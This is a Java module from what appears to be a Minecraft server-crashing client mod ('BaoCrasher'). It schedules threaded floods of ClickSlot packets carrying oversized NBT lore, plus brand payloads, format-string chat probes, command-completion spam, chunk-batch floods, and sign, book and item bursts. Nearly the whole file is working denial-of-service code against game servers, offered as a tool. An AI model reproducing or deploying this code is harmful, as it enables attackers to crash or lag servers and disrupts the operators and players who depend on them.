package com.baosmp.baocrashv10.modules;

import com.baosmp.baocrashv10.helpers.PacketHelper;
import com.baosmp.baocrashv10.helpers.PayloadHelper;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.client.MinecraftClient;
import net.minecraft.component.DataComponentTypes;
import net.minecraft.component.type.NbtComponent;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.network.packet.c2s.play.RequestCommandCompletionsC2SPacket;
import net.minecraft.screen.ScreenHandler;
import net.minecraft.screen.slot.SlotActionType;

import java.util.Random;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;

public class NetProfile {

    private static final MinecraftClient mc = MinecraftClient.getInstance();
    private static final Random RNG = new Random();
    private static final AtomicBoolean active = new AtomicBoolean(false);
    private static volatile ScheduledExecutorService pool;

    public static boolean isActive() { return active.get(); }

    public static void shutdown() {
        active.set(false);
        ScheduledExecutorService p = pool;
        pool = null;
        if (p != null) p.shutdownNow();
    }

    public static void toggle(int workers, int perCycle, int intervalMs, String profile) {
        if (active.get()) { shutdown(); return; }
        if (!active.compareAndSet(false, true)) return;
        pool = Executors.newScheduledThreadPool(Math.min(workers, 8), r -> {
            Thread t = new Thread(r, "BaoCrasher-NetProfile");
            t.setDaemon(true);
            return t;
        });
        for (int w = 0; w < workers; w++) {
            final int wid = w;
            pool.scheduleWithFixedDelay(() -> {
                if (!active.get() || !PacketHelper.isConnected()) return;
                for (int i = 0; i < perCycle; i++) sendCycle(wid, profile);
            }, 0, intervalMs, TimeUnit.MILLISECONDS);
        }
    }

    private static void sendCycle(int wid, String profile) {
        switch (profile) {
            case "item"    -> sendItem(wid);
            case "payload" -> sendPayload(wid);
            case "text"    -> sendText(wid);
            case "query"   -> sendQuery(wid);
            case "full"    -> { sendItem(wid); sendPayload(wid); sendText(wid); sendQuery(wid); }
        }
    }

    private static void sendItem(int wid) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            ScreenHandler h = mc.player.currentScreenHandler;
            if (h == null) return;
            NbtCompound root = new NbtCompound();
            NbtList lore = new NbtList();
            String filler = "A".repeat(200 + (wid * 37) % 800);
            for (int i = 0; i < 20; i++) lore.add(NbtString.of(filler));
            root.put("Lore", lore);
            ItemStack stack = new ItemStack(Items.STONE);
            stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
            int slot = Math.min(20 + (wid % 9), h.slots.size() - 1);
            PacketHelper.send(new ClickSlotC2SPacket(
                h.syncId, h.getRevision(), slot, 0, SlotActionType.PICKUP_ALL,
                stack, Int2ObjectMaps.emptyMap()));
        });
    }

    private static void sendPayload(int wid) { PayloadHelper.sendBrand(wid, 200 + wid % 40); }

    private static void sendText(int wid) {
        String[] t = { "probe" + wid, "..", "%1$s%1$s%1$s%1$s", "{" + wid + "}", "tick" + RNG.nextInt(99999) };
        String msg = t[wid % t.length];
        if (msg.length() > 250) msg = msg.substring(0, 250);
        final String out = msg;
        PacketHelper.onClient(() -> PacketHelper.sendChat(out));
    }

    private static void sendQuery(int wid) {
        String payload = "/" + "a".repeat(10 + wid % 40) + " " + RNG.nextInt(9999);
        PacketHelper.send(new RequestCommandCompletionsC2SPacket(wid, payload));
    }

    public static void keepAliveRun(int count, int intervalMs, long loops) {
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor(r -> {
            Thread t = new Thread(r, "BaoCrasher-KeepAlive"); t.setDaemon(true); return t;
        });
        final long[] i = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (i[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int k = 0; k < count; k++) PayloadHelper.sendChunkBatch(k);
            i[0]++;
        }, 0, intervalMs, TimeUnit.MILLISECONDS);
    }

    public static void signRun(int workers, int perWorker, int depth) {
        WorkerPool.burstSign(workers, perWorker, depth);
    }

    public static void bookRun(int workers, int perWorker, int pages, int chars) {
        WorkerPool.burstBook(workers, perWorker, pages, chars);
    }

    public static void itemRun(int workers, int perWorker, int loreLines, int lineLen) {
        WorkerPool.burstItem(workers, perWorker, loreLines, lineLen);
    }
}